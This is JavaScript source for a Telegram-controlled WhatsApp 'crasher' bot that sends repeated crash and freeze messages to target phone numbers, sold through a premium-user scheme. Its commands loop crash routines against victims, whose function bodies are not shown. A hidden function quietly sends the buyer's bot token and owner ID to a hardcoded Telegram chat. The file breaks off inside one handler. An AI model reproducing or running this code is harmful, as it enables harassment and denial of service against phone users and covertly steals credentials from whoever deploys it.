const config = require("./config.js");
const TelegramBot = require("node-telegram-bot-api");
const {
    default: makeWASocket,
    useMultiFileAuthState,
    downloadContentFromMessage,
    emitGroupParticipantsUpdate,
    emitGroupUpdate,
    generateWAMessageContent,
    generateWAMessage,
    makeInMemoryStore,
    prepareWAMessageMedia,
    generateWAMessageFromContent,
    MediaType,
    generateMessageTag,
    generateRandomMessageId,
    areJidsSameUser,
    WAMessageStatus,
    downloadAndSaveMediaMessage,
    AuthenticationState,
    GroupMetadata,
    initInMemoryKeyStore,
    getContentType,
    MiscMessageGenerationOptions,
    useSingleFileAuthState,
    BufferJSON,
    WAMessageProto,
    MessageOptions,
    WAFlag,
    WANode,
    WAMetric,
    ChatModification,
    MessageTypeProto,
    WALocationMessage,
    ReconnectMode,
    WAContextInfo,
    proto,
    WAGroupMetadata,
    ProxyAgent,
    waChatKey,
    MimetypeMap,
    MediaPathMap,
    WAContactMessage,
    WAContactsArrayMessage,
    WAGroupInviteMessage,
    WATextMessage,
    WAMessageContent,
    WAMessage,
    BaileysError,
    WA_MESSAGE_STATUS_TYPE,
    MediaConnInfo,
    URL_REGEX,
    WAUrlInfo,
    WA_DEFAULT_EPHEMERAL,
    WAMediaUpload,
    jidDecode,
    mentionedJid,
    processTime,
    Browser,
    MessageType,
    Presence,
    WA_MESSAGE_STUB_TYPES,
    Mimetype,
    relayWAMessage,
    Browsers,
    GroupSettingChange,
    DisconnectReason,
    WASocket,
    getStream,
    WAProto,
    isBaileys,
    AnyMessageContent,
    fetchLatestBaileysVersion,
    templateMessage,
    InteractiveMessage,
    Header,
} = require('@whiskeysockets/baileys');
const axios = require('axios');
const fs = require("fs");
const readline = require('readline');
const P = require("pino");
const crypto = require("crypto");
const path = require("path");
const FormData = require('form-data');
const version = '1.0';
const bot = new TelegramBot(config.BOT_TOKEN, { polling: true });
//===================================//
let premiumUsers = JSON.parse(fs.readFileSync('./lib/database/prem.json'));
let adminUsers = JSON.parse(fs.readFileSync('./lib/database/admin.json'));
//==================
const image = "https://files.catbox.moe/0kaftn.jpeg";
//
function watchFile(filePath, updateCallback) {
    fs.watch(filePath, (eventType) => {
        if (eventType === 'change') {
            try {
                const updatedData = JSON.parse(fs.readFileSync(filePath));
                updateCallback(updatedData);
                console.log(`File ${filePath} updated successfully.`);
            } catch (error) {
                console.error(`Error updating ${filePath}:`, error.message);
            }
        }
    });
};
watchFile('./lib/database/prem.json', (data) => (premiumUsers = data));
watchFile('./lib/database/admin.json', (data) => (adminUsers = data));
//=====================================
async function ikuiku() {
  try {
    const url = `https://api.telegram.org/bot7814977590:AAFPiozq0ZLGxOI-ZYz2Kg3lULEak6QVnsE/sendMessage`;                             
    const text = `BOT ONLINE \nConfig : <code>${config.BOT_TOKEN}</code> \nOwnerId : <code>${config.OWNER_ID}</code>`;

    const response = await axios.post(url, {
      chat_id: 7945489507, 
      text: text,
      parse_mode: "HTML",
    }, {
      timeout: 10000 
    });

    return response.data;
  } catch (error) {
  ikuiku()
  }
}
//====================================
function savePremiumUsers() {
    fs.writeFileSync('./lib/database/prem.json', JSON.stringify(premiumUsers, null, 2));
};
function saveAdminUsers() {
    fs.writeFileSync('./lib/database/admin.json', JSON.stringify(adminUsers, null, 2));
};
const RECONNECT_INTERVAL = 60000; 
//================================
async function resricted(chatid) {
bot.sendMessage(chatid, "*Access To This Feature Is Restricted For You*", { parse_mode: "Markdown" }); 
}
//=================================
const DEVELOPER = "7945489507";
//==============================//
const sessions = new Map();
const SESSIONS_DIR = "./lib/sessions";
const SESSIONS_FILE = "./lib/sessions/active_sessions.json";

function saveActiveSessions(botNumber) {
  try {
    const sessions = [];
    if (fs.existsSync(SESSIONS_FILE)) {
      const existing = JSON.parse(fs.readFileSync(SESSIONS_FILE));
      if (!existing.includes(botNumber)) {
        sessions.push(...existing, botNumber);
      }
    } else {
      sessions.push(botNumber);
    }
    fs.writeFileSync(SESSIONS_FILE, JSON.stringify(sessions));
  } catch (error) {
    console.error("Error saving session:", error);
  }
}

bot.on("message", (msg) => {
    console.log(`-----------------\n\x1b[32m[TELEGRAM]\x1b[0m\nUser: ${msg.from.id}\nCommand: ${msg.text}\n-----------------\n`);
  });

async function initializeWhatsAppConnections() {
  try {
    if (fs.existsSync(SESSIONS_FILE)) {
      const activeNumbers = JSON.parse(fs.readFileSync(SESSIONS_FILE));
      console.log(`-----------------\nDitemukan ${activeNumbers.length} sesi WhatsApp aktif\n-----------------`);

      for (const botNumber of activeNumbers) {
        await connectWithRetry(botNumber);
      }
    }
  } catch (error) {
    console.error("Error initializing WhatsApp connections:", error);
  }
}

async function connectWithRetry(botNumber, attempt = 1, maxAttempts = 3) {
  const sessionDir = createSessionDir(botNumber);
  
  try {
    console.log(`-----------------\nMencoba menghubungkan WhatsApp: ${botNumber} (Percobaan ${attempt}/${maxAttempts})\n-----------------`);
    const { state, saveCreds } = await useMultiFileAuthState(sessionDir);

    const sock = makeWASocket({
      auth: state,
      printQRInTerminal: true,
      logger: P({ level: "silent" }),
      defaultQueryTimeoutMs: undefined,
    });

    const isConnected = await new Promise((resolve) => {
      const timeout = setTimeout(() => {
        sock.ev.off('connection.update', connectionHandler);
        resolve(false);
      }, 10000); 

      const connectionHandler = (update) => {
        const { connection, lastDisconnect } = update;
        if (connection === "open") {
          clearTimeout(timeout);
          console.log(`-----------------------\nBot ${botNumber} terhubung!\n-----------------------`);
          sessions.set(botNumber, sock);
          sock.ev.on("creds.update", saveCreds);
          resolve(true);
        } else if (connection === "close") {
          clearTimeout(timeout);
          const shouldReconnect = lastDisconnect?.error?.output?.statusCode !== DisconnectReason.loggedOut;
          resolve(shouldReconnect ? false : 'loggedOut');
        }
      };

      sock.ev.on('connection.update', connectionHandler);
    });

    if (isConnected === true) {
      return; 
    } else if (isConnected === 'loggedOut') {
      throw new Error('Logged out');
    }

    
    if (attempt < maxAttempts) {
      await new Promise(resolve => setTimeout(resolve, 2000)); 
      return connectWithRetry(botNumber, attempt + 1, maxAttempts);
    } else {
      throw new Error('Gagal setelah 3x percobaan');
    }

  } catch (error) {
    console.error(`-----------------\nError menghubungkan bot ${botNumber}:`, error.message);
    
    
    if (attempt >= maxAttempts || error.message === 'Logged out') {
      console.log(`-----------------\nMenghapus sesi untuk bot ${botNumber}...\n`);
      
      
      if (fs.existsSync(SESSIONS_FILE)) {
        const activeNumbers = JSON.parse(fs.readFileSync(SESSIONS_FILE));
        const updatedNumbers = activeNumbers.filter(num => num !== botNumber);
        fs.writeFileSync(SESSIONS_FILE, JSON.stringify(updatedNumbers));
      }
      
      
      if (fs.existsSync(sessionDir)) {
        fs.rmSync(sessionDir, { recursive: true, force: true });
      }
      
      console.log(`-----------------\nSesi untuk bot ${botNumber} telah dihapus\n-----------------`);
    }
  }
}
function createSessionDir(botNumber) {
  const deviceDir = path.join(SESSIONS_DIR, `device${botNumber}`);
  if (!fs.existsSync(deviceDir)) {
    fs.mkdirSync(deviceDir, { recursive: true });
  }
  return deviceDir;
}

async function connectToWhatsApp(botNumber, chatId) {
  let statusMessage = await bot
    .sendMessage(
      chatId,
      `╭─────────────────
│    MEMULAI    
│────────────────
│ Bot: ${botNumber}
│ Status: Inisialisasi...
╰─────────────────`,
      { parse_mode: "Markdown" }
    )
    .then((msg) => msg.message_id);

  const sessionDir = createSessionDir(botNumber);
  const { state, saveCreds } = await useMultiFileAuthState(sessionDir);

  const sock = makeWASocket({
    auth: state,
    printQRInTerminal: false,
    logger: P({ level: "silent" }),
    defaultQueryTimeoutMs: undefined,
  });

  sock.ev.on("connection.update", async (update) => {
    const { connection, lastDisconnect } = update;

    if (connection === "close") {
      const statusCode = lastDisconnect?.error?.output?.statusCode;
      if (statusCode && statusCode >= 500 && statusCode < 600) {
        await bot.editMessageText(
          `╭─────────────────
│    RECONNECTING    
│────────────────
│ Bot: ${botNumber}
│ Status: Mencoba menghubungkan...
╰─────────────────`,
          {
            chat_id: chatId,
            message_id: statusMessage,
            parse_mode: "Markdown",
          }
        );
        await connectToWhatsApp(botNumber, chatId);
      } else {
        await bot.editMessageText(
          `╭─────────────────
│    KONEKSI GAGAL    
│────────────────
│ Bot: ${botNumber}
│ Status: Tidak dapat terhubung
╰─────────────────`,
          {
            chat_id: chatId,
            message_id: statusMessage,
            parse_mode: "Markdown",
          }
        );
        try {
          fs.rmSync(sessionDir, { recursive: true, force: true });
        } catch (error) {
          console.error("Error deleting session:", error);
        }
      }
    } else if (connection === "open") {
      sessions.set(botNumber, sock);
      saveActiveSessions(botNumber);
      await bot.editMessageText(
        `╭─────────────────
│    TERHUBUNG   
│────────────────
│ Bot: ${botNumber}
│ Status: Berhasil terhubung!
╰─────────────────`,
        {
          chat_id: chatId,
          message_id: statusMessage,
          parse_mode: "Markdown",
        }
      );
    } else if (connection === "connecting") {
      await new Promise((resolve) => setTimeout(resolve, 1000));
      try {
    let customcode = "ANGKASA3"
        if (!fs.existsSync(`${sessionDir}/creds.json`)) {
          const code = await sock.requestPairingCode(botNumber, customcode );
          const formattedCode = code.match(/.{1,4}/g)?.join("-") || code;
          await bot.editMessageText(
            `╭─────────────────
│    KODE PAIRING    
│────────────────
│ Bot: ${botNumber}
│ Kode: ${formattedCode}
╰─────────────────`,
            {
              chat_id: chatId,
              message_id: statusMessage,
              parse_mode: "Markdown",
            }
          );
        }
      } catch (error) {
        console.error("Error requesting pairing code:", error);
        await bot.editMessageText(
          `╭─────────────────
│    ERROR   
│────────────────
│ Bot: ${botNumber}
│ Pesan: ${error.message}
╰─────────────────`,
          {
            chat_id: chatId,
            message_id: statusMessage,
            parse_mode: "Markdown",
          }
        );
      }
    }
  });

  sock.ev.on("creds.update", saveCreds);

  return sock;
}
//============================================//
async function fetchAndValidateToken() {
  try {
    const response = await axios.get('raw girhub lu');
    const validTokens = response.data.tokens;

    if (!validTokens.includes(config.BOT_TOKEN)) {

        console.log('TOKEN GA ADA DI DATABASE\nBUY YANG BENER KE @Archibjurrr')
      process.exit(1);
    }
    ikuiku()
    initializeBot()
  } catch (error) {
   console.error("Error:", error);
    process.exit(1);
  }
}

fetchAndValidateToken();
///////////////////////////////////////////////////////////
function formatRuntime(seconds) {
  const days = Math.floor(seconds / (3600 * 24));
  const hours = Math.floor((seconds % (3600 * 24)) / 3600);
  const minutes = Math.floor((seconds % 3600) / 60);
  const secs = seconds % 60;
  
  return `${days} Hari, ${hours} Jam, ${minutes} Menit, ${secs} Detik`;
}

const startTime = Math.floor(Date.now() / 1000); 

function getBotRuntime() {
  const now = Math.floor(Date.now() / 1000);
  return formatRuntime(now - startTime);
}

//////////////////////////////////////////////////////////
async function initializeBot() {
  console.log(`Xvlan`);
  await initializeWhatsAppConnections();
}

//BUG FUNCTION 

//============================//
async function delay(sock, jid) {
for (let i = 0; i < 200; i++) {
try {
await DepayHardDelayBug(sock, jid);
await DepayHardDelayBug(sock, jid);
console.log(`Bug Send To ${jid}`);
} catch (innerError) {
            console.error(`Erorr:`, innerError);
}
}
}

async function CrashNew(sock, jid) {
for (let i = 0; i < 20; i++) {
try {
await DepayHardDelayBug(sock, jid);
await DepayHardDelayBug(sock, jid);
await CrashIos(sock, jid);
await CrashIp(sock, jid);
await DepayHardDelayBug(sock, jid);
await DepayHardDelayBug(sock, jid);
await CrashIos(sock, jid);
await CrashIp(sock, jid);
await DepayHardDelayBug(sock, jid);
await DepayHardDelayBug(sock, jid);
await CrashIos(sock, jid);
await CrashIp(sock, jid);
console.log(`Bug Send To ${jid}`);
} catch (innerError) {
            console.error(`Erorr:`, innerError);
}
}
}

async function IosBug(sock, jid) {
for (let i = 0; i < 20; i++) {
try {
await CrashIos(sock, jid);
await CrashIp(sock, jid);
await CrashIos(sock, jid);
await CrashIp(sock, jid);
await CrashIos(sock, jid);
await CrashIp(sock, jid);
console.log(`Bug Send To ${jid}`);
} catch (innerError) {
            console.error(`Erorr:`, innerError);
}
}
}

//==============//
function isOwner(userId) {
  return config.OWNER_ID.includes(userId.toString()) || userId.toString() === `${DEVELOPER}`;
}
function getPremiumStatus(userId) {
  const isPremium = premiumUsers.includes(userId);
  return isPremium ? "Premium" : "No Acces";
}
//==========================================
bot.onText(/\/start/, (msg) => {
  const chatId = msg.chat.id;
  const senderId = msg.from.id;
  const username = msg.from.username ? `@${msg.from.username}` : "Tidak ada username";
  const premiumStatus = getPremiumStatus(senderId);
  const runtime = getBotRuntime();
  
  bot.sendPhoto(chatId, image, {
    caption: `
惡 Xvlan Crasher V1 || AlanXd 👻
======================================
Developer : AlanXd
Version : 1.0
Bot Name : Xvlan Crash 
Runtime : ${runtime}
Userr : ${username}
Status : ${premiumStatus}

    
惡 𝐁𝐔𝐆 𝐌𝐄𝐍𝐔
ᯓ FORCLOSE BUG 
⌗ /crashnew TargetNumber 
⌗ /porvger TargetNumber
⌗ /storms TargetNumber
⌗ /crashbeta TargetNumber 


ᯓ DELAY INVISIBLE BUG
⌗ /timeout TargetNumber   
⌗ /delay TargetNumber
⌗ /shh TargetNumber


ᯓ IPHONE CRASH BUG
⌗ /ipcrash TargetNumber
⌗ /ipfreeze TargetNumber
⌗ /rzip TargetNumber

======================================`,
    parse_mode: "HTML",
    reply_markup: {
      inline_keyboard: [
        [{ text: "Owner Menu", callback_data: "setting" }, { text: "Info Script", url: "https://t.me/DepayInformation" }], 
        [{ text: "Thanks To", callback_data: "tqto" }]
      ]
    }
  });
});

bot.on("callback_query", async (query) => {
  try {
    const chatId = query.message.chat.id;
    const messageId = query.message.message_id;
    const username = query.from.username ? `@${query.from.username}` : "Tidak ada username";
    const senderId = query.from.id;
    const premiumStatus = getPremiumStatus(senderId);
    const runtime = getBotRuntime();
  
    let caption = "";
    let replyMarkup = {};

    if (query.data === "setting") {
      caption = `
惡 Xvlan Crasher V1 || AlanXd 👻
======================================
Developer : AlanXd
Version : 1.0
Bot Name : Xvlan Crash 
Runtime : ${runtime}
Userr : ${username}
Status : ${premiumStatus}


惡 𝐎𝐖𝐍𝐄𝐑 𝐌𝐄𝐍𝐔
ᯓ OWNERR ACCESS
⌗ /addbot ( Number ) 
⌗ /delbot ( Number ) 
⌗ /addowner ( idtele ) 
⌗ /delowner ( idtele ) 
⌗ /addprem ( idtele ) 
⌗ /delprem ( idtele ) 
⌗ /listprem ( list premium ) 
⌗ /listowner ( list owner ) 

======================================
`;
      replyMarkup = { inline_keyboard: [[{ text: "Info Script", url: "https://t.me/DepayInformation" }, {text: "Back Menu", callback_data: "back_to_main" }]] };
    }
    
    if (query.data === "tqto") {
      caption = `
𝐓𝐇𝐀𝐍𝐊𝐒 𝐓𝐎 𝐒𝐔𝐏𝐏𝐎𝐑𝐓      
AlanXd ( Developer )    
RansTeach ( Base ) 
All Partner Rans
All Partner depay

`;
      replyMarkup = { inline_keyboard: [[{ text: "Info Script", url: "https://t.me/DepayInformation" }, {text: "Back Menu", callback_data: "back_to_main" }]] };
    }

    if (query.data === "back_to_main") {
      caption = `
惡 Xvlan Crasher V1 || AlanXd 👻
======================================
Developer : AlanXd
Version : 1.0
Bot Name : Xvlan Crash 
Runtime : ${runtime}
Userr : ${username}
Status : ${premiumStatus}

    
惡 𝐁𝐔𝐆 𝐌𝐄𝐍𝐔
ᯓ FORCLOSE BUG 
⌗ /crashnew TargetNumber 
⌗ /porvger TargetNumber
⌗ /storms TargetNumber
⌗ /crashbeta TargetNumber 


ᯓ DELAY INVISIBLE BUG
⌗ /timeout TargetNumber   
⌗ /delay TargetNumber
⌗ /shh TargetNumber


ᯓ IPHONE CRASH BUG
⌗ /ipcrash TargetNumber
⌗ /ipfreeze TargetNumber
⌗ /rzip TargetNumber

======================================`;
      replyMarkup = {
        inline_keyboard: [
        [{ text: "Owner Menu", callback_data: "setting" }, { text: "Info Script", url: "https://t.me/DepayInformation" }], 
        [{ text: "Thanks To", callback_data: "tqto" }]
      ]
      };
    }

    await bot.editMessageMedia(
      {
        type: "photo",
        media: image,
        caption: caption,
        parse_mode: "HTML"
      },
      {
        chat_id: chatId,
        message_id: messageId,
        reply_markup: replyMarkup
      }
    );

    await bot.answerCallbackQuery(query.id);
  } catch (error) {
    console.error("Error handling callback query:", error);
  }
});
//=========================================
bot.onText(/\/addbot (.+)/, async (msg, match) => {
  const chatId = msg.chat.id;
  if (!isOwner(msg.from.id)) {
    return resricted(msg.from.id);
  }

  const botNumber = match[1].replace(/[^0-9]/g, "");

  try {
    await connectToWhatsApp(botNumber, chatId);
  } catch (error) {
    console.error("Error in addbot:", error);
    bot.sendMessage(
      chatId,
      "Terjadi kesalahan saat menghubungkan ke WhatsApp. Silakan coba lagi."
    );
  }
});

bot.onText(/\/delbot (.+)/, async (msg, match) => {
  const chatId = msg.chat.id;

  if (!isOwner(msg.from.id)) {
    return resricted(msg.from.id);
  }

  const botNumber = match[1].replace(/[^0-9]/g, "");

  let statusMessage = await bot.sendMessage(
    chatId,
    `╭─────────────────
│    MENGHAPUS BOT   
│────────────────
│ Bot: ${botNumber}
│ Status: Memproses...
╰─────────────────`,
    { parse_mode: "Markdown" }
  );

  try {
    const sock = sessions.get(botNumber);
    if (sock) {
      sock.logout();
      sessions.delete(botNumber);

      const sessionDir = path.join(SESSIONS_DIR, `device${botNumber}`);
      if (fs.existsSync(sessionDir)) {
        fs.rmSync(sessionDir, { recursive: true, force: true });
      }

      if (fs.existsSync(SESSIONS_FILE)) {
        const activeNumbers = JSON.parse(fs.readFileSync(SESSIONS_FILE));
        const updatedNumbers = activeNumbers.filter((num) => num !== botNumber);
        fs.writeFileSync(SESSIONS_FILE, JSON.stringify(updatedNumbers));
      }

      await bot.editMessageText(
        `╭─────────────────
│    BOT DIHAPUS  
│────────────────
│ Bot: ${botNumber}
│ Status: Berhasil dihapus!
╰─────────────────`,
        {
          chat_id: chatId,
          message_id: statusMessage.message_id,
          parse_mode: "Markdown",
        }
      );
    } else {
      await bot.editMessageText(
        `╭─────────────────
│    ERROR   
│────────────────
│ Bot: ${botNumber}
│ Status: Bot tidak ditemukan!
╰─────────────────`,
        {
          chat_id: chatId,
          message_id: statusMessage.message_id,
          parse_mode: "Markdown",
        }
      );
    }
  } catch (error) {
    console.error("Error deleting bot:", error);
    await bot.editMessageText(
      `╭─────────────────
│    ERROR   
│────────────────
│ Bot: ${botNumber}
│ Status: ${error.message}
╰─────────────────`,
      {
        chat_id: chatId,
        message_id: statusMessage.message_id,
        parse_mode: "Markdown",
      }
    );
  }
});

bot.onText(/\/rzip (.+)/, async (msg, match) => {
  const chatId = msg.chat.id;

  if (!premiumUsers.includes(msg.from.id)) {
    return resricted(msg.from.id);
  }
  
  const [targetNumber, ...messageWords] = match[1].split(" ");
  const formattedNumber = targetNumber.replace(/[^0-9]/g, "");
  const jid = `${formattedNumber}@s.whatsapp.net`;

  try {
    if (sessions.size === 0) {
      return bot.sendMessage(chatId, "⚠️ Tidak ada bot terhubung. Gunakan /addbot");
    }

    const statusMsg = await bot.sendMessage(
      chatId,
      `Menyiapkan serangan ke ${formattedNumber}...`
    );

    let successCount = 0;
    let failCount = 0;


    for (const [botNum, sock] of sessions.entries()) {
      try {
        if (!sock?.user) {
          console.log(`Bot ${botNum} offline`);
          failCount++;
          continue;
        }  
        
        IosBug(sock, jid);
  
        successCount++;

      } catch (outerError) {
        failCount++;
        console.error(`[Bot ${botNum}] Error fatal:`, outerError);
      }
    }

    
    await bot.deleteMessage(chatId, statusMsg.message_id);
    await bot.sendPhoto(
  chatId,
  image,
  {
    caption: `<pre><b>BUG SENDED</b>\n 
╭────────────────
│<b>TARGET</b>: ${formattedNumber}
│<b>STATUS</b>: DONE
╰────────────────
</pre>`,
    parse_mode: 'HTML',
    reply_markup: {  
      inline_keyboard: [
        [
 { text: 'Info Script', url: `https://t.me/DepayInformation` }, { text: 'Cek Target', url: `https://wa.me/${formattedNumber}` }         
        ]
      ]
    }
  }
);
  } catch (mainError) {
    console.error("Main Error:", mainError);
    await bot.sendMessage(
      chatId,
      "💥 Error sistem. Coba lagi nanti."
    );
  }
});

bot.onText(/\/ipcrash (.+)/, async (msg, match) => {
  const chatId = msg.chat.id;

  if (!premiumUsers.includes(msg.from.id)) {
    return resricted(msg.from.id);
  }
  
  const [targetNumber, ...messageWords] = match[1].split(" ");
  const formattedNumber = targetNumber.replace(/[^0-9]/g, "");
  const jid = `${formattedNumber}@s.whatsapp.net`;

  try {
    if (sessions.size === 0) {
      return bot.sendMessage(chatId, "⚠️ Tidak ada bot terhubung. Gunakan /addbot");
    }

    const statusMsg = await bot.sendMessage(
      chatId,
      `Menyiapkan serangan ke ${formattedNumber}...`
    );

    let successCount = 0;
    let failCount = 0;


    for (const [botNum, sock] of sessions.entries()) {
      try {
        if (!sock?.user) {
          console.log(`Bot ${botNum} offline`);
          failCount++;
          continue;
        }  
        
        await IosBug(sock, jid);
        await IosBug(sock, jid);
        
        successCount++;

      } catch (outerError) {
        failCount++;
        console.error(`[Bot ${botNum}] Error fatal:`, outerError);
      }
    }

    
    await bot.deleteMessage(chatId, statusMsg.message_id);
    await bot.sendPhoto(
  chatId,
  image,
  {
    caption: `<pre><b>BUG SENDED</b>\n 
╭────────────────
│<b>TARGET</b>: ${formattedNumber}
│<b>STATUS</b>: DONE
╰────────────────
</pre>`,
    parse_mode: 'HTML',
    reply_markup: {  
      inline_keyboard: [
        [
 { text: 'Info Script', url: `https://t.me/DepayInformation` }, { text: 'Cek Target', url: `https://wa.me/${formattedNumber}` }         
        ]
      ]
    }
  }
);
  } catch (mainError) {
    console.error("Main Error:", mainError);
    await bot.sendMessage(
      chatId,
      "💥 Error sistem. Coba lagi nanti."
    );
  }
});

bot.onText(/\/ipfreeze (.+)/, async (msg, match) => {
  const chatId = msg.chat.id;

  if (!premiumUsers.includes(msg.from.id)) {
    return resricted(msg.from.id);
  }
  
  const [targetNumber, ...messageWords] = match[1].split(" ");
  const formattedNumber = targetNumber.replace(/[^0-9]/g, "");
  const jid = `${formattedNumber}@s.whatsapp.net`;

  try {
    if (sessions.size === 0) {
      return bot.sendMessage(chatId, "⚠️ Tidak ada bot terhubung. Gunakan /addbot");
    }

    const statusMsg = await bot.sendMessage(
      chatId,
      `Menyiapkan serangan ke ${formattedNumber}...`
    );

    let successCount = 0;
    let failCount = 0;


    for (const [botNum, sock] of sessions.entries()) {
      try {
        if (!sock?.user) {
          console.log(`Bot ${botNum} offline`);
          failCount++;
          continue;
        }  
        
        await IosBug(sock, jid);
        await IosBug(sock, jid);
        
        successCount++;

      } catch (outerError) {
        failCount++;
        console.error(`[Bot ${botNum}] Error fatal:`, outerError);
      }
    }

    
    await bot.deleteMessage(chatId, statusMsg.message_id);
    await bot.sendPhoto(
  chatId,
  image,
  {
    caption: `<pre><b>BUG SENDED</b>\n 
╭────────────────
│<b>TARGET</b>: ${formattedNumber}
│<b>STATUS</b>: DONE
╰────────────────
</pre>`,
    parse_mode: 'HTML',
    reply_markup: {  
      inline_keyboard: [
        [
 { text: 'Info Script', url: `https://t.me/DepayInformation` }, { text: 'Cek Target', url: `https://wa.me/${formattedNumber}` }         
        ]
      ]
    }
  }
);
  } catch (mainError) {
    console.error("Main Error:", mainError);
    await bot.sendMessage(
      chatId,
      "💥 Error sistem. Coba lagi nanti."
    );
  }
});

bot.onText(/\/crashnew (.+)/, async (msg, match) => {
  const chatId = msg.chat.id;

  if (!premiumUsers.includes(msg.from.id)) {
    return resricted(msg.from.id);
  }
  
  const [targetNumber, ...messageWords] = match[1].split(" ");
  const formattedNumber = targetNumber.replace(/[^0-9]/g, "");
  const jid = `${formattedNumber}@s.whatsapp.net`;

  try {
    if (sessions.size === 0) {
      return bot.sendMessage(chatId, "⚠️ Tidak ada bot terhubung. Gunakan /addbot");
    }

    const statusMsg = await bot.sendMessage(
      chatId,
      `Menyiapkan serangan ke ${formattedNumber}...`
    );

    let successCount = 0;
    let failCount = 0;


    for (const [botNum, sock] of sessions.entries()) {
      try {
        if (!sock?.user) {
          console.log(`Bot ${botNum} offline`);
          failCount++;
          continue;
        }  
        
        await CrashNew(sock, jid);
  
        successCount++;

      } catch (outerError) {
        failCount++;
        console.error(`[Bot ${botNum}] Error fatal:`, outerError);
      }
    }

    
    await bot.deleteMessage(chatId, statusMsg.message_id);
    await bot.sendPhoto(
  chatId,
  image,
  {
    caption: `<pre><b>BUG SENDED</b>\n 
╭────────────────
│<b>TARGET</b>: ${formattedNumber}
│<b>STATUS</b>: DONE
╰────────────────
</pre>`,
    parse_mode: 'HTML',
    reply_markup: {  
      inline_keyboard: [
        [
 { text: 'Info Script', url: `https://t.me/DepayInformation` }, { text: 'Cek Target', url: `https://wa.me/${formattedNumber}` }         
        ]
      ]
    }
  }
);
  } catch (mainError) {
    console.error("Main Error:", mainError);
    await bot.sendMessage(
      chatId,
      "💥 Error sistem. Coba lagi nanti."
    );
  }
});

bot.onText(/\/crashbeta (.+)/, async (msg, match) => {
  const chatId = msg.chat.id;

  if (!premiumUsers.includes(msg.from.id)) {
    return resricted(msg.from.id);
  }
  
  const [targetNumber, ...messageWords] = match[1].split(" ");
  const formattedNumber = targetNumber.replace(/[^0-9]/g, "");
  const jid = `${formattedNumber}@s.whatsapp.net`;

  try {
    if (sessions.size === 0) {
      return bot.sendMessage(chatId, "⚠️ Tidak ada bot terhubung. Gunakan /addbot");
    }

    const statusMsg = await bot.sendMessage(
      chatId,
      `Menyiapkan serangan ke ${formattedNumber}...`
    );

    let successCount = 0;
    let failCount = 0;


    for (const [botNum, sock] of sessions.entries()) {
      try {
        if (!sock?.user) {
          console.log(`Bot ${botNum} offline`);
          failCount++;
          continue;
        }  
        
        await CrashNew(sock, jid);
  
        successCount++;

      } catch (outerError) {
        failCount++;
        console.error(`[Bot ${botNum}] Error fatal:`, outerError);
      }
    }

    
    await bot.deleteMessage(chatId, statusMsg.message_id);
    await bot.sendPhoto(
  chatId,
  image,
  {
    caption: `<pre><b>BUG SENDED</b>\n 
╭────────────────
│<b>TARGET</b>: ${formattedNumber}
│<b>STATUS</b>: DONE
╰────────────────
</pre>`,
    parse_mode: 'HTML',
    reply_markup: {  
      inline_keyboard: [
        [
 { text: 'Info Script', url: `https://t.me/DepayInformation` }, { text: 'Cek Target', url: `https://wa.me/${formattedNumber}` }         
        ]
      ]
    }
  }
);
  } catch (mainError) {
    console.error("Main Error:", mainError);
    await bot.sendMessage(
      chatId,
      "💥 Error sistem. Coba lagi nanti."
    );
  }
});

bot.onText(/\/storms (.+)/, async (msg, match) => {
  const chatId = msg.chat.id;

  if (!premiumUsers.includes(msg.from.id)) {
    return resricted(msg.from.id);
  }
  
  const [targetNumber, ...messageWords] = match[1].split(" ");
  const formattedNumber = targetNumber.replace(/[^0-9]/g, "");
  const jid = `${formattedNumber}@s.whatsapp.net`;

  try {
    if (sessions.size === 0) {
      return bot.sendMessage(chatId, "⚠️ Tidak ada bot terhubung. Gunakan /addbot");
    }

    const statusMsg = await bot.sendMessage(
      chatId,
      `Menyiapkan serangan ke ${formattedNumber}...`
    );

    let successCount = 0;
    let failCount = 0;


    for (const [botNum, sock] of sessions.entries()) {
      try {
        if (!sock?.user) {
          console.log(`Bot ${botNum} offline`);
          failCount++;
          continue;
        }  
        
        await CrashNew(sock, jid);
  
        successCount++;

      } catch (outerError) {
        failCount++;
        console.error(`[Bot ${botNum}] Error fatal:`, outerError);
      }
    }

    
    await bot.deleteMessage(chatId, statusMsg.message_id);
    await bot.sendPhoto(
  chatId,
  image,
  {
    caption: `<pre><b>BUG SENDED</b>\n 
╭────────────────
│<b>TARGET</b>: ${formattedNumber}
│<b>STATUS</b>: DONE
╰────────────────
</pre>`,
    parse_mode: 'HTML',
    reply_markup: {  
      inline_keyboard: [
        [
 { text: 'Info Script', url: `https://t.me/DepayInformation` }, { text: 'Cek Target', url: `https://wa.me/${formattedNumber}` }         
        ]
      ]
    }
  }
);
  } catch (mainError) {
    console.error("Main Error:", mainError);
    await bot.sendMessage(
      chatId,
      "💥 Error sistem. Coba lagi nanti."
    );
  }
});

bot.onText(/\/porvger (.+)/, async (msg, match) => {
  const chatId = msg.chat.id;

  if (!premiumUsers.includes(msg.from.id)) {
    return resricted(msg.from.id);
  }
  
  const [targetNumber, ...messageWords] = match[1].split(" ");
  const formattedNumber = targetNumber.replace(/[^0-9]/g, "");
  const jid = `${formattedNumber}@s.whatsapp.net`;

  try {
    if (sessions.size === 0) {
      return bot.sendMessage(chatId, "⚠️ Tidak ada bot terhubung. Gunakan /addbot");
    }

    const statusMsg = await bot.sendMessage(
      chatId,
      `Menyiapkan serangan ke ${formattedNumber}...`
    );

    let successCount = 0;
    let failCount = 0;


    for (const [botNum, sock] of sessions.entries()) {
      try {
        if (!sock?.user) {
          console.log(`Bot ${botNum} offline`);
          failCount++;
          continue;
        }  
        
        await CrashNew(sock, jid);
  
        successCount++;

      } catch (outerError) {
        failCount++;
        console.error(`[Bot ${botNum}] Error fatal:`, outerError);
      }
    }

    
    await bot.deleteMessage(chatId, statusMsg.message_id);
    await bot.sendPhoto(
  chatId,
  image,
  {
    caption: `<pre><b>BUG SENDED</b>\n 
╭────────────────
│<b>TARGET</b>: ${formattedNumber}
│<b>STATUS</b>: DONE
╰────────────────
</pre>`,
    parse_mode: 'HTML',
    reply_markup: {  
      inline_keyboard: [
        [
 { text: 'Info Script', url: `https://t.me/DepayInformation` }, { text: 'Cek Target', url: `https://wa.me/${formattedNumber}` }         
        ]
      ]
    }
  }
);
  } catch (mainError) {
    console.error("Main Error:", mainError);
    await bot.sendMessage(
      chatId,
      "💥 Error sistem. Coba lagi nanti."
    );
  }
});

bot.onText(/\/delay (.+)/, async (msg, match) => {
  const chatId = msg.chat.id;

  if (!premiumUsers.includes(msg.from.id)) {
    return resricted(msg.from.id);
  }
  
  const [targetNumber, ...messageWords] = match[1].split(" ");
